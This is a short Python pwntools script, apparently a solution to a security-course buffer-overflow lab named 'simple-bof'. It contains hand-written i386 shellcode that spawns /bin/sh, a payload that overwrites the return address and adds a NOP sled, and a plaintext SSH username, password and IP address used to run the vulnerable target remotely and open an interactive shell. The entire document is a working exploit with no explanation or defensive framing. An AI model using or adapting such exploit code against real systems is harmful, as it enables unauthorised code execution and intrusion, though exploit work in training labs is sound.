from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''

payload  = cyclic(cyclic_find(0x616f6161))
payload += p32(0xdeadbeef)
payload += p32(0x080492ab) #0xffffd3e5
payload += b'\x90'*20 
payload += asm(shellcode)

s = ssh(user='lab03', host='54.156.238.139', password='c3235984')
p = s.process('/home/lab03/simple-bof/target', cwd='/home/lab03/simple-bof')
p.sendline(payload)
p.interactive()
